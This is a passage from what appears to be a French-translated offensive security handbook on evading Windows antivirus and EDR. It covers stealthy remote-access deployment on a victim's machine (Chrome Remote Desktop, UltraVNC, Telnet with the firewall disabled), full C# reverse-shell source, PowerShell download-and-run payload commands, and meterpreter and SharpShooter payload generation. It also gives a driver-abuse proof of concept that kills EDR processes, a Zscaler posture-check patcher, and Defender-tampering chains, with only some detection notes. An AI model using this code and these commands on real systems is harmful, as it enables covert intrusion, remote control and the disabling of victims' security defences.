
## <span class="translation-source-anchor" id="using-trusted-software"></span>Utilisation de logiciels de confiance

### <span class="translation-source-anchor" id="chrome-remote-desktop"></span>Bureau à distance Chrome

Comme décrit dans [**cet article de blog**](https://trustedsec.com/blog/abusing-chrome-remote-desktop-on-red-team-operations-a-practical-guide), il est facile de déployer Chrome Remote Desktop sur le PC d’une victime, puis de s’en servir pour en prendre le contrôle et maintenir la persistance :<sup>[[35]](#references)</sup>
1. Téléchargez depuis https://remotedesktop.google.com/, cliquez sur « Configurer via SSH », puis cliquez sur le fichier MSI pour Windows afin de le télécharger.
2. Exécutez silencieusement le programme d’installation sur la machine de la victime (droits d’administrateur requis) : `msiexec /i chromeremotedesktophost.msi /qn`
3. Retournez sur la page Chrome Remote Desktop et cliquez sur Suivant. L’assistant vous demandera alors de vous authentifier ; cliquez sur le bouton Autoriser pour continuer.
4. Exécutez la commande fournie en y apportant les ajustements nécessaires : `"%PROGRAMFILES(X86)%\Google\Chrome Remote Desktop\CurrentVersion\remoting_start_host.exe" --code="YOUR_UNIQUE_CODE" --redirect-url="https://remotedesktop.google.com/_/oauthredirect" --name=%COMPUTERNAME% --pin=111111` (le paramètre `--pin` définit le code PIN sans utiliser l’interface graphique).
 

## <span class="translation-source-anchor" id="advanced-evasion"></span>Techniques d’évasion avancées

{{#ref}}
virtualized-payload-execution.md
{{#endref}}

L’évasion est un sujet très complexe ; il faut parfois prendre en compte de nombreuses sources de télémétrie différentes au sein d’un même système. Il est donc pratiquement impossible de passer complètement inaperçu dans des environnements matures.

Chaque environnement auquel vous serez confronté aura ses propres points forts et ses propres faiblesses.

Je vous encourage vivement à regarder cette présentation de [@ATTL4S](https://twitter.com/DaniLJ94) pour vous familiariser avec des techniques d’évasion plus avancées.


{{#ref}}
https://vimeo.com/502507556?embedded=true&owner=32913914&source=vimeo_logo
{{#endref}}

Voici également une excellente présentation de [@mariuszbit](https://twitter.com/mariuszbit) sur l’évasion en profondeur.


{{#ref}}
https://www.youtube.com/watch?v=IbA7Ung39o4
{{#endref}}

## <span class="translation-source-anchor" id="old-techniques"></span>**Anciennes techniques**

### <span class="translation-source-anchor" id="check-which-parts-defender-finds-as-malicious"></span>**Vérifier quelles parties Defender détecte comme malveillantes**

Vous pouvez utiliser [**ThreatCheck**](https://github.com/rasta-mouse/ThreatCheck), qui va **supprimer des parties du binaire** jusqu’à **déterminer quelle partie Defender** considère comme malveillante, puis vous la présenter.\
Un autre outil qui fait **la même chose est** [**avred**](https://github.com/dobin/avred), un service accessible sur le Web à l’adresse [**https://avred.r00ted.ch/**](https://avred.r00ted.ch/)

### <span class="translation-source-anchor" id="telnet-server"></span>**Serveur Telnet**

Jusqu’à Windows 10, toutes les versions de Windows étaient livrées avec un **serveur Telnet** que vous pouviez installer (en tant qu’administrateur) avec la commande suivante :

```bash
pkgmgr /iu:"TelnetServer" /quiet
```

Faites-le **démarrer** au démarrage du système et **lancez-le** maintenant :

```bash
sc config TlntSVR start= auto obj= localsystem
```

**Modifier le port Telnet** (furtivité) et désactiver le pare-feu :

```
tlntadmn config port=80
netsh advfirewall set allprofiles state off
```

### UltraVNC

Téléchargez-le depuis : [http://www.uvnc.com/downloads/ultravnc.html](http://www.uvnc.com/downloads/ultravnc.html) (choisissez les téléchargements binaires, pas le programme d’installation)

**SUR L’HÔTE** : exécutez _**winvnc.exe**_ et configurez le serveur :

- Activez l’option _Désactiver l’icône de la barre d’état_
- Définissez un mot de passe dans _Mot de passe VNC_
- Définissez un mot de passe dans _Mot de passe en lecture seule_

Ensuite, déplacez le binaire _**winvnc.exe**_ et le fichier **nouvellement** créé _**UltraVNC.ini**_ sur la machine **victime**

#### <span class="translation-source-anchor" id="reverse-connection"></span>**Connexion inverse**

L’**attaquant** doit **exécuter sur** son **hôte** le binaire `vncviewer.exe -listen 5900` afin qu’il soit **prêt** à recevoir une **connexion VNC** inverse. Ensuite, sur la machine **victime** : démarrez le démon winvnc avec `winvnc.exe -run` et exécutez `winwnc.exe [-autoreconnect] -connect <attacker_ip>::5900`

**AVERTISSEMENT :** Pour rester discret, vous devez éviter certaines choses

- Ne démarrez pas `winvnc` s’il est déjà en cours d’exécution, sinon une [fenêtre contextuelle](https://i.imgur.com/1SROTTl.png) apparaîtra. Vérifiez s’il est en cours d’exécution avec `tasklist | findstr winvnc`
- Ne démarrez pas `winvnc` sans `UltraVNC.ini` dans le même répertoire, sinon [la fenêtre de configuration](https://i.imgur.com/rfMQWcf.png) s’ouvrira
- N’exécutez pas `winvnc -h` pour obtenir de l’aide, sinon une [fenêtre contextuelle](https://i.imgur.com/oc18wcu.png) apparaîtra

### GreatSCT

Téléchargez-le depuis : [https://github.com/GreatSCT/GreatSCT](https://github.com/GreatSCT/GreatSCT)

```
git clone https://github.com/GreatSCT/GreatSCT.git
cd GreatSCT/setup/
./setup.sh
cd ..
./GreatSCT.py
```

Dans GreatSCT :

```
use 1
list #Listing available payloads
use 9 #rev_tcp.py
set lhost 10.10.14.0
sel lport 4444
generate #payload is the default name
#This will generate a meterpreter xml and a rcc file for msfconsole
```

Démarrez maintenant l’**écouteur** avec `msfconsole -r file.rc`, puis **exécutez** la **charge utile XML** avec :

```
C:\Windows\Microsoft.NET\Framework\v4.0.30319\msbuild.exe payload.xml
```

**La version actuelle de Defender mettra fin au processus très rapidement.**

Pour les tâches MSBuild chargées à partir d’une DLL .NET précompilée plutôt que compilées en ligne, consultez [Les tâches .NET précompilées de MSBuild](../generic-hacking/reverse-shells/windows.md#precompiled-net-tasks).

### <span class="translation-source-anchor" id="compiling-our-own-reverse-shell"></span>Compiler notre propre shell inversé

https://medium.com/@Bank_Security/undetectable-c-c-reverse-shells-fab4c0ec4f15

#### <span class="translation-source-anchor" id="first-c-revershell"></span>Premier shell inversé en C#

Compilez-le avec :

```
c:\windows\Microsoft.NET\Framework\v4.0.30319\csc.exe /t:exe /out:back2.exe C:\Users\Public\Documents\Back1.cs.txt
```

Utilisez-le avec :

```
back.exe <ATTACKER_IP> <PORT>
```

```csharp
// From https://gist.githubusercontent.com/BankSecurity/55faad0d0c4259c623147db79b2a83cc/raw/1b6c32ef6322122a98a1912a794b48788edf6bad/Simple_Rev_Shell.cs
using System;
using System.Text;
using System.IO;
using System.Diagnostics;
using System.ComponentModel;
using System.Linq;
using System.Net;
using System.Net.Sockets;


namespace ConnectBack
{
	public class Program
	{
		static StreamWriter streamWriter;

		public static void Main(string[] args)
		{
			using(TcpClient client = new TcpClient(args[0], System.Convert.ToInt32(args[1])))
			{
				using(Stream stream = client.GetStream())
				{
					using(StreamReader rdr = new StreamReader(stream))
					{
						streamWriter = new StreamWriter(stream);

						StringBuilder strInput = new StringBuilder();

						Process p = new Process();
						p.StartInfo.FileName = "cmd.exe";
						p.StartInfo.CreateNoWindow = true;
						p.StartInfo.UseShellExecute = false;
						p.StartInfo.RedirectStandardOutput = true;
						p.StartInfo.RedirectStandardInput = true;
						p.StartInfo.RedirectStandardError = true;
						p.OutputDataReceived += new DataReceivedEventHandler(CmdOutputDataHandler);
						p.Start();
						p.BeginOutputReadLine();

						while(true)
						{
							strInput.Append(rdr.ReadLine());
							//strInput.Append("\n");
							p.StandardInput.WriteLine(strInput);
							strInput.Remove(0, strInput.Length);
						}
					}
				}
			}
		}

		private static void CmdOutputDataHandler(object sendingProcess, DataReceivedEventArgs outLine)
        {
            StringBuilder strOutput = new StringBuilder();

            if (!String.IsNullOrEmpty(outLine.Data))
            {
                try
                {
                    strOutput.Append(outLine.Data);
                    streamWriter.WriteLine(strOutput);
                    streamWriter.Flush();
                }
                catch (Exception err) { }
            }
        }

	}
}
```

### <span class="translation-source-anchor" id="c-using-compiler"></span>Utiliser le compilateur C#

```
C:\Windows\Microsoft.NET\Framework\v4.0.30319\Microsoft.Workflow.Compiler.exe REV.txt.txt REV.shell.txt
```

[REV.txt : https://gist.github.com/BankSecurity/812060a13e57c815abe21ef04857b066](https://gist.github.com/BankSecurity/812060a13e57c815abe21ef04857b066)

[REV.shell : https://gist.github.com/BankSecurity/f646cb07f2708b2b3eabea21e05a2639](https://gist.github.com/BankSecurity/f646cb07f2708b2b3eabea21e05a2639)

Téléchargement et exécution automatiques :

```csharp
64bit:
powershell -command "& { (New-Object Net.WebClient).DownloadFile('https://gist.githubusercontent.com/BankSecurity/812060a13e57c815abe21ef04857b066/raw/81cd8d4b15925735ea32dff1ce5967ec42618edc/REV.txt', '.\REV.txt') }" && powershell -command "& { (New-Object Net.WebClient).DownloadFile('https://gist.githubusercontent.com/BankSecurity/f646cb07f2708b2b3eabea21e05a2639/raw/4137019e70ab93c1f993ce16ecc7d7d07aa2463f/Rev.Shell', '.\Rev.Shell') }" && C:\Windows\Microsoft.Net\Framework64\v4.0.30319\Microsoft.Workflow.Compiler.exe REV.txt Rev.Shell

32bit:
powershell -command "& { (New-Object Net.WebClient).DownloadFile('https://gist.githubusercontent.com/BankSecurity/812060a13e57c815abe21ef04857b066/raw/81cd8d4b15925735ea32dff1ce5967ec42618edc/REV.txt', '.\REV.txt') }" && powershell -command "& { (New-Object Net.WebClient).DownloadFile('https://gist.githubusercontent.com/BankSecurity/f646cb07f2708b2b3eabea21e05a2639/raw/4137019e70ab93c1f993ce16ecc7d7d07aa2463f/Rev.Shell', '.\Rev.Shell') }" && C:\Windows\Microsoft.Net\Framework\v4.0.30319\Microsoft.Workflow.Compiler.exe REV.txt Rev.Shell
```


{{#ref}}
https://gist.github.com/BankSecurity/469ac5f9944ed1b8c39129dc0037bb8f
{{#endref}}

Liste des obfuscateurs C# : [https://github.com/NotPrab/.NET-Obfuscator](https://github.com/NotPrab/.NET-Obfuscator)

### C++

```
sudo apt-get install mingw-w64

i686-w64-mingw32-g++ prometheus.cpp -o prometheus.exe -lws2_32 -s -ffunction-sections -fdata-sections -Wno-write-strings -fno-exceptions -fmerge-all-constants -static-libstdc++ -static-libgcc
```

- [https://github.com/paranoidninja/ScriptDotSh-MalwareDevelopment/blob/master/prometheus.cpp](https://github.com/paranoidninja/ScriptDotSh-MalwareDevelopment/blob/master/prometheus.cpp)
- [https://astr0baby.wordpress.com/2013/10/17/customizing-custom-meterpreter-loader/](https://astr0baby.wordpress.com/2013/10/17/customizing-custom-meterpreter-loader/)
- [https://www.blackhat.com/docs/us-16/materials/us-16-Mittal-AMSI-How-Windows-10-Plans-To-Stop-Script-Based-Attacks-And-How-Well-It-Does-It.pdf](https://www.blackhat.com/docs/us-16/materials/us-16-Mittal-AMSI-How-Windows-10-Plans-To-Stop-Script-Based-Attacks-And-How-Well-It-Does-It.pdf)
- [https://github.com/l0ss/Grouper2](https://github.com/l0ss/Grouper2)
- [http://www.labofapenetrationtester.com/2016/05/practical-use-of-javascript-and-com-for-pentesting.html](http://www.labofapenetrationtester.com/2016/05/practical-use-of-javascript-and-com-for-pentesting.html)
- [http://niiconsulting.com/checkmate/2018/06/bypassing-detection-for-a-reverse-meterpreter-shell/](http://niiconsulting.com/checkmate/2018/06/bypassing-detection-for-a-reverse-meterpreter-shell/)

### <span class="translation-source-anchor" id="using-python-for-build-injectors-example"></span>Utiliser Python pour créer des injecteurs — exemple :

- [https://github.com/cocomelonc/peekaboo](https://github.com/cocomelonc/peekaboo)

### <span class="translation-source-anchor" id="other-tools"></span>Autres outils

```bash
# Veil Framework:
https://github.com/Veil-Framework/Veil

# Shellter
https://www.shellterproject.com/download/

# Sharpshooter
# https://github.com/mdsecactivebreach/SharpShooter
# Javascript Payload Stageless:
SharpShooter.py --stageless --dotnetver 4 --payload js --output foo --rawscfile ./raw.txt --sandbox 1=contoso,2,3

# Stageless HTA Payload:
SharpShooter.py --stageless --dotnetver 2 --payload hta --output foo --rawscfile ./raw.txt --sandbox 4 --smuggle --template mcafee

# Staged VBS:
SharpShooter.py --payload vbs --delivery both --output foo --web http://www.foo.bar/shellcode.payload --dns bar.foo --shellcode --scfile ./csharpsc.txt --sandbox 1=contoso --smuggle --template mcafee --dotnetver 4

# Donut:
https://github.com/TheWover/donut

# Vulcan
https://github.com/praetorian-code/vulcan
```

### <span class="translation-source-anchor" id="more"></span>En savoir plus

- [https://github.com/Seabreg/Xeexe-TopAntivirusEvasion](https://github.com/Seabreg/Xeexe-TopAntivirusEvasion)

## <span class="translation-source-anchor" id="bring-your-own-vulnerable-driver-byovd--killing-avedr-from-kernel-space"></span>Apportez votre propre pilote vulnérable (BYOVD) – Neutralisation des antivirus/EDR depuis le noyau

Storm-2603 a utilisé un petit utilitaire en ligne de commande appelé **Antivirus Terminator** pour désactiver les protections des terminaux avant de déployer un rançongiciel. L’outil apporte son **propre pilote vulnérable mais signé** et en abuse pour effectuer des opérations privilégiées dans le noyau que même les services antivirus à processus protégé (PPL) ne peuvent pas bloquer.<sup>[[12]](#references)</sup>

Points clés à retenir
1. **Pilote signé** : le fichier déposé sur le disque est `ServiceMouse.sys`, mais le binaire est le pilote légitimement signé `AToolsKrnl64.sys` d’« System In-Depth Analysis Toolkit » d’Antiy Labs. Comme le pilote porte une signature Microsoft valide, il se charge même lorsque l’application de la signature des pilotes (DSE) est activée.
2. **Installation du service** :
   ```powershell
   sc create ServiceMouse type= kernel binPath= "C:\Windows\System32\drivers\ServiceMouse.sys"
   sc start  ServiceMouse
   ```
   La première ligne enregistre le pilote comme **service du noyau** et la seconde le démarre afin que `\\.\ServiceMouse` devienne accessible depuis l’espace utilisateur.
3. **Codes IOCTL exposés par le pilote**
   | Code IOCTL | Fonctionnalité                              |
   |-----------:|-----------------------------------------|
   | `0x99000050` | Terminer un processus arbitraire par PID (utilisé pour arrêter les services Defender/EDR) |
   | `0x990000D0` | Supprimer un fichier quelconque du disque |
   | `0x990001D0` | Décharger le pilote et supprimer le service |

   Preuve de concept minimale en C :
   ```c
   #include <windows.h>
   
   int main(int argc, char **argv){
       DWORD pid = strtoul(argv[1], NULL, 10);
       HANDLE hDrv = CreateFileA("\\\\.\\ServiceMouse", GENERIC_READ|GENERIC_WRITE, 0, NULL, OPEN_EXISTING, 0, NULL);
       DeviceIoControl(hDrv, 0x99000050, &pid, sizeof(pid), NULL, 0, NULL, NULL);
       CloseHandle(hDrv);
       return 0;
   }
   ```
4. **Pourquoi cela fonctionne** : BYOVD contourne entièrement les protections en mode utilisateur ; le code exécuté dans le noyau peut ouvrir des processus *protégés* , les terminer ou altérer des objets du noyau, indépendamment de PPL/PP, ELAM ou d’autres fonctionnalités de renforcement de la sécurité.

Détection / atténuation
•  Activer la liste de blocage des pilotes vulnérables de Microsoft (`HVCI`, `Smart App Control`) afin que Windows refuse de charger `AToolsKrnl64.sys`.
•  Surveiller la création de nouveaux services du *noyau* et déclencher une alerte lorsqu’un pilote est chargé depuis un répertoire accessible en écriture à tous ou ne figure pas sur la liste d’autorisation.
•  Surveiller les handles en mode utilisateur vers des objets de périphérique personnalisés, suivis d’appels suspects à `DeviceIoControl`.

### <span class="translation-source-anchor" id="bypassing-zscaler-client-connector-posture-checks-via-on-disk-binary-patching"></span>Contourner les contrôles de posture de Zscaler Client Connector en modifiant le binaire sur le disque

Le **Client Connector** de Zscaler applique localement des règles de posture des appareils et s’appuie sur RPC Windows pour communiquer les résultats aux autres composants. Deux choix de conception peu robustes rendent possible un contournement complet :

1. L’évaluation de posture se déroule **entièrement côté client** (un booléen est envoyé au serveur).
2. Les points de terminaison RPC internes vérifient uniquement que l’exécutable qui se connecte est **signé par Zscaler** (via `WinVerifyTrust`).<sup>[[11]](#references)</sup>

En **modifiant quatre binaires signés sur le disque** , ces deux mécanismes peuvent être neutralisés :

| Binaire | Logique d’origine modifiée | Résultat |
|--------|------------------------|---------|
| `ZSATrayManager.exe` | `devicePostureCheck() → return 0/1` | Renvoie toujours `1`, ce qui rend chaque vérification conforme |
| `ZSAService.exe` | Appel indirect à `WinVerifyTrust` | Remplacé par des NOP ⇒ tout processus (même non signé) peut se connecter aux canaux RPC |
| `ZSATrayHelper.dll` | `verifyZSAServiceFileSignature()` | Remplacé par `mov eax,1 ; ret` |
| `ZSATunnel.exe` | Vérifications d’intégrité sur le tunnel | Court-circuitées |

Extrait minimal du correcteur :

```python
pattern = bytes.fromhex("44 89 AC 24 80 02 00 00")
replacement = bytes.fromhex("C6 84 24 80 02 00 00 01")  # force result = 1

with open("ZSATrayManager.exe", "r+b") as f:
    data = f.read()
    off = data.find(pattern)
    if off == -1:
        print("pattern not found")
    else:
        f.seek(off)
        f.write(replacement)
```

Après avoir remplacé les fichiers d’origine et redémarré la pile de services :

* **Toutes** les vérifications de posture affichent un état **vert/conforme**.
* Des binaires non signés ou modifiés peuvent ouvrir les points de terminaison RPC de canal nommé (p. ex. `\\RPC Control\\ZSATrayManager_talk_to_me`).
* L’hôte compromis obtient un accès sans restriction au réseau interne défini par les stratégies Zscaler.

Cette étude de cas montre comment des décisions de confiance prises entièrement côté client et de simples vérifications de signature peuvent être contournées en modifiant quelques octets.

## <span class="translation-source-anchor" id="microsoft-defender-btrsys-trusted-functionality-abuse"></span>Abus des fonctionnalités approuvées de Microsoft Defender `BTR.sys`

Le pilote **Boot-Time Removal** de Defender constitue un contre-exemple intéressant au BYOVD classique. `BTR.sys` est un composant de remédiation légitime signé par Microsoft, sans vulnérabilité de corruption de mémoire ni interface IOCTL ; après avoir obtenu un accès administrateur et le privilège `SeLoadDriverPrivilege`, un opérateur peut plutôt falsifier sa transaction de remédiation privée et obtenir les opérations prévues sur les fichiers et le registre en Ring 0. Il s’agit d’un **mécanisme de neutralisation des antivirus/EDR après compromission, et non d’un vecteur d’accès initial ni d’escalade de privilèges**, et le pilote peut être extrait de la ressource `MpEngine.dll` `BOOTTIMETOOL` propre à la cible, plutôt que d’importer un pilote tiers qui attirerait l’attention.<sup>[[36]](#references)</sup>

### <span class="translation-source-anchor" id="staging-the-one-shot-driver"></span>Préparation du pilote à usage unique

Defender dépose généralement la ressource sous la forme d’un fichier `[a-z]{8}.sys` au nom aléatoire et enregistre un service de noyau portant un nom similaire. `DriverEntry` lit la valeur `Args` du service, ouvre le flux NTFS ADS référencé, déchiffre et valide la liste d’actions, écrit les retours et renvoie `0xC0000056` (`STATUS_DELETE_PENDING`) après une exécution réussie afin que le pilote se décharge au lieu de rester résident. Un service falsifié présente les valeurs caractéristiques suivantes.<sup>[[36]](#references)[[37]](#references)</sup>

```text
Type         = 1
Start        = 1
ErrorControl = 0
ImagePath    = \??\C:\Windows\System32\drivers\<random>.sys
Group        = Boot Bus Extender
Args         = C:\Windows\System32\drivers\<random>.sys:changelist
```

Le flux `:changelist` contient un blob chiffré par RC4. Les versions analysées réutilisent une clé fixe de 256 octets ; le chiffrement ne constitue donc pas une frontière d’autorisation. Un texte en clair valide comporte un en-tête global de 24 octets (`Magic=0xFEE1DEAD`, `Version=2`, `PayloadOffset=0x10`, CRC de l’en-tête et identifiant de transaction dérivé de la charge utile), suivi d’un chemin de retour UTF-16 terminé par un caractère nul et d’un nombre quelconque d’éléments. Chaque élément comporte un en-tête de 16 octets (`DataSize`, `Action`, `HeaderCRC`, `DataCRC`) ainsi que des données propres à l’action, se terminant par **exactement quatre octets NUL**. Chaque région d’en-tête/de données est vérifiée indépendamment avec le polynôme CRC-32 `0xEDB88320`, l’état initial `0xFFFFFFFF` et **sans XOR final** (`~CRC32`) ; l’état du CRC est réinitialisé pour chaque région.<sup>[[36]](#references)[[37]](#references)</sup>

Les ID d’action acceptés exposent les primitives de noyau suivantes.<sup>[[36]](#references)[[37]](#references)</sup>

| ID | Données de l’élément | Résultat |
| --- | --- | --- |
| 1 | `[UTF-16 path]` | Supprimer un fichier, y compris un fichier verrouillé |
| 2 | `[UTF-16 path]` | Supprimer un répertoire vide |
| 3 | `[Flags][source][destination]` | Déplacer un fichier vers un chemin protégé choisi par l’attaquant ; une destination vide signifie supprimer |
| 4 | `[Flags][key path]` | Supprimer récursivement une clé de registre |
| 5 | `[Flags][key path + "\\" + value]` | Supprimer une valeur de registre |
| 6 | `[Flags][type][size][key path + "\\" + value][data]` | Créer/mettre à jour une valeur de registre et créer les chemins de clé manquants |

Pour les actions 5 et 6, le séparateur clé/valeur utilisé sur le fil est constitué de **deux barres obliques inverses consécutives** ; un chemin formaté conventionnellement ne sera pas correctement séparé. Le fichier de retour reprend essentiellement la requête, mais les quatre premiers octets de données de chaque élément deviennent son `NTSTATUS` résultant. Pour les actions 1 et 2, qui ne comportent pas de champ d’indicateurs initial, BTR décale le chemin dans les quatre octets réservés de fin pour faire de la place à cet état.<sup>[[36]](#references)</sup>

### <span class="translation-source-anchor" id="btr_cli-workflow-and-early-boot-window"></span>Fonctionnement de `BTR_CLI` et fenêtre de démarrage précoce

[`BTR_CLI`](https://github.com/Dump-GUY/BTR_CLI) met en œuvre la chaîne complète : extraire `BTR.sys` de Defender local, créer `<random>.sys:changelist` et un flux de retour, sérialiser/vérifier la somme de contrôle/chiffrer des actions chaînées, créer directement la clé de registre du service, puis appeler `NtLoadDriver` pour `-trigger now` ou le laisser comme pilote de démarrage système pour `-trigger boot`. La préparation directe dans le registre évite le chemin SCM normal `CreateServiceW` et ne génère donc **pas** l’événement 7045 d’installation de service. Les artefacts déclenchés au démarrage peuvent ensuite être supprimés avec `BTR_CLI.exe -cleanup <service_name>`.<sup>[[36]](#references)[[37]](#references)</sup>

```powershell
# Runtime: remove protected security-service registrations from Ring 0
BTR_CLI.exe -chain -item "4|HKLM\SYSTEM\CurrentControlSet\Services\WdFilter" -item "4|HKLM\SYSTEM\CurrentControlSet\Services\WinDefend" -trigger now

# Boot: delete a security driver before its user-mode protection stack starts
BTR_CLI.exe -a 1 -s "C:\Windows\System32\drivers\wd\WdFilter.sys" -trigger boot
```

`Start=0` n’est pas utilisable, car BTR effectue des opérations d’E/S sur les fichiers depuis `DriverEntry` avant que la pile de stockage et le lien `SystemRoot` soient prêts. Avec `Start=1` et le groupe de haute priorité `Boot Bus Extender`, l’exécution a plutôt lieu en phase 1 : NTFS est utilisable, mais de nombreux pilotes de sécurité démarrés avec le système et services EDR en mode utilisateur ne sont pas encore initialisés. Les filtres démarrés au démarrage, tels que `WdFilter`, peuvent déjà être chargés, mais BTR peut supprimer leurs binaires ou leur configuration de service avant le prochain démarrage, ainsi que supprimer les exécutables de service avant que SCM ne les lance. ELAM ne comble pas cette lacune, car BTR s’exécute après l’évaluation au démarrage et possède une signature Microsoft valide.<sup>[[36]](#references)</sup>

Plusieurs actions sont exécutées dans une même transaction. Le PoC place l’action 1 en tête pour le chemin codé en dur `\SystemRoot\Temp\BootClean.log` : BTR crée ce journal, puis traite sa propre demande de suppression et l’efface avant de se décharger. Cela réduit les traces, tandis que le placement des commentaires dans `<random>.sys:<random>.dat` permet de supprimer le pilote et les deux flux ensemble.<sup>[[36]](#references)[[37]](#references)</sup>

### <span class="translation-source-anchor" id="high-signal-detection-correlations"></span>Corrélations de détection à fort signal

Les règles fondées uniquement sur la signature et la liste de blocage des pilotes vulnérables de Microsoft ne permettent pas de contrer l’abus des fonctionnalités prévues de BTR. Privilégiez les corrélations comportementales suivantes, en distinguant les activités légitimes issues de Defender d’un lanceur quelconque.<sup>[[36]](#references)</sup>

- **Sysmon 15 :** la création de `.sys:changelist` est systématique lors de la préparation de BTR. Un flux ADS `.dat` associé au même fichier `.sys` est particulièrement suspect, car Defender place normalement ses commentaires sous `C:\ProgramData\Microsoft\Windows Defender\Scans\RebootActions\`.
- **Sysmon 12/13 sans System 7045 :** corrélez la création directe de `HKLM\SYSTEM\CurrentControlSet\Services\<random>` contenant `Args=...:changelist` et `Group=Boot Bus Extender` en l’absence d’événement d’installation SCM correspondant.
- **Sysmon 6 -> 23 :** corrélez le chargement d’un pilote BTR connu provenant d’une source autre que Defender avec la suppression ultérieure de fichiers attribuée à `System`/PID 4, en particulier lorsqu’il s’agit de binaires de sécurité.
- **Sysmon 11 -> 23 :** déclenchez une alerte en cas de création puis suppression rapide de `\SystemRoot\Temp\BootClean.log` par `System`/PID 4.
- Limitez et auditez l’attribution et l’activation de `SeLoadDriverPrivilege` ; une signature Microsoft ne suffit pas à établir la confiance lorsqu’un pilote d’outil de sécurité est préparé par `cmd.exe`, PowerShell ou un processus inconnu.

## <span class="translation-source-anchor" id="abusing-protected-process-light-ppl-to-tamper-avedr-with-lolbins"></span>Abus de Protected Process Light (PPL) pour altérer les antivirus/EDR avec des LOLBIN

Protected Process Light (PPL) applique une hiérarchie de signataires et de niveaux, de sorte que seuls les processus protégés de niveau égal ou supérieur peuvent altérer les uns les autres. Du point de vue offensif, si vous pouvez lancer légitimement un binaire compatible PPL et contrôler ses arguments, vous pouvez transformer une fonctionnalité bénigne (par exemple, la journalisation) en primitive d’écriture limitée, adossée à PPL et ciblant les répertoires protégés utilisés par les antivirus/EDR.<sup>[[16]](#references)[[17]](#references)[[18]](#references)[[19]](#references)[[20]](#references)</sup>

Conditions pour qu’un processus s’exécute en tant que PPL
- L’EXE cible (et toutes les DLL chargées) doit être signé avec un EKU compatible PPL.
- Le processus doit être créé à l’aide de CreateProcess avec les indicateurs : `EXTENDED_STARTUPINFO_PRESENT | CREATE_PROTECTED_PROCESS`.
- Un niveau de protection compatible correspondant au signataire du binaire doit être demandé (par exemple, `PROTECTION_LEVEL_ANTIMALWARE_LIGHT` pour les signataires antimalware, `PROTECTION_LEVEL_WINDOWS` pour les signataires Windows). Des niveaux incorrects entraîneront un échec à la création.

Voir également ici une introduction plus générale à PP/PPL et à la protection de LSASS :

{{#ref}}
stealing-credentials/credentials-protections.md
{{#endref}}

Outils de lancement
- Outil open source : CreateProcessAsPPL (sélectionne le niveau de protection et transmet les arguments à l’EXE cible) :
  - [https://github.com/2x7EQ13/CreateProcessAsPPL](https://github.com/2x7EQ13/CreateProcessAsPPL)<sup>[[19]](#references)</sup>
- Modèle d’utilisation :

```text
CreateProcessAsPPL.exe <level 0..4> <path-to-ppl-capable-exe> [args...]
# example: spawn a Windows-signed component at PPL level 1 (Windows)
CreateProcessAsPPL.exe 1 C:\Windows\System32\ClipUp.exe <args>
# example: spawn an anti-malware signed component at level 3
CreateProcessAsPPL.exe 3 <anti-malware-signed-exe> <args>
```

Primitive LOLBIN : ClipUp.exe
- Le binaire système signé `C:\Windows\System32\ClipUp.exe` se lance lui-même et accepte un paramètre permettant d’écrire un fichier journal à un emplacement spécifié par l’appelant.
- Lorsqu’il est lancé en tant que processus PPL, l’écriture du fichier bénéficie de la protection PPL.
- ClipUp ne peut pas analyser les chemins contenant des espaces ; utilisez des chemins courts 8.3 pour désigner des emplacements normalement protégés.

Outils d’aide pour les chemins courts 8.3
- Lister les noms courts : `dir /x` dans chaque répertoire parent.
- Déduire le chemin court dans cmd : `for %A in ("C:\ProgramData\Microsoft\Windows Defender\Platform") do @echo %~sA`

Chaîne d’exploitation (résumé)
1) Lancez le LOLBIN compatible PPL (ClipUp) avec `CREATE_PROTECTED_PROCESS` au moyen d’un lanceur (par exemple, CreateProcessAsPPL).
2) Transmettez à ClipUp l’argument du chemin du journal pour forcer la création d’un fichier dans un répertoire AV protégé (par exemple, Defender Platform). Utilisez des noms courts 8.3 si nécessaire.
3) Si le binaire cible est normalement ouvert/verrouillé par l’AV pendant son exécution (par exemple, MsMpEng.exe), planifiez l’écriture au démarrage, avant le lancement de l’AV, en installant un service à démarrage automatique qui s’exécute de manière fiable plus tôt. Vérifiez l’ordre de démarrage avec Process Monitor (journalisation du démarrage).
4) Au redémarrage, l’écriture bénéficiant de la protection PPL a lieu avant que l’AV ne verrouille ses binaires, ce qui corrompt le fichier cible et empêche le démarrage.

Exemple d’appel (chemins masqués/raccourcis pour des raisons de sécurité) :

```text
# Run ClipUp as PPL at Windows signer level (1) and point its log to a protected folder using 8.3 names
CreateProcessAsPPL.exe 1 C:\Windows\System32\ClipUp.exe -ppl C:\PROGRA~3\MICROS~1\WINDOW~1\Platform\<ver>\samplew.dll
```

Remarques et contraintes
- Vous ne pouvez pas contrôler le contenu écrit par ClipUp, hormis son emplacement ; cette primitive convient à la corruption plutôt qu’à l’injection précise de contenu.
- Nécessite des droits d’administrateur local/SYSTEM pour installer/démarrer un service, ainsi qu’une fenêtre de redémarrage.
- Le minutage est essentiel : la cible ne doit pas être ouverte ; l’exécution au démarrage évite les verrouillages de fichier.

Détections
- Création de processus `ClipUp.exe` avec des arguments inhabituels, en particulier lorsque le parent est un lanceur non standard, au moment du démarrage.
- Nouveaux services configurés pour démarrer automatiquement des binaires suspects et se lancer systématiquement avant Defender/l’AV. Examinez la création ou la modification de services précédant les échecs de démarrage de Defender.
- Surveillance de l’intégrité des fichiers des binaires Defender et des répertoires Platform ; repérez les créations/modifications de fichiers inattendues par des processus dotés d’indicateurs de processus protégé.
- Télémétrie ETW/EDR : recherchez les processus créés avec `CREATE_PROTECTED_PROCESS` et l’utilisation anormale du niveau PPL par des binaires autres que ceux de l’AV.

Mesures d’atténuation
- WDAC/Intégrité du code : restreindre les binaires signés autorisés à s’exécuter en tant que PPL et les processus parents autorisés ; bloquer l’invocation de ClipUp en dehors des contextes légitimes.
- Hygiène des services : restreindre la création et la modification des services à démarrage automatique et surveiller toute manipulation de l’ordre de démarrage.
- S’assurer que la protection contre les altérations de Defender et les protections au démarrage anticipé sont activées ; examiner les erreurs de démarrage signalant une corruption des binaires.
- Envisager de désactiver la génération de noms courts 8.3 sur les volumes hébergeant les outils de sécurité, si cela est compatible avec votre environnement (tester soigneusement).

## <span class="translation-source-anchor" id="tampering-microsoft-defender-via-platform-version-folder-symlink-hijack"></span>Altération de Microsoft Defender par détournement de lien symbolique du dossier de version de la plateforme

Windows Defender choisit la plateforme à partir de laquelle il s’exécute en énumérant les sous-dossiers de :
- `C:\ProgramData\Microsoft\Windows Defender\Platform\`

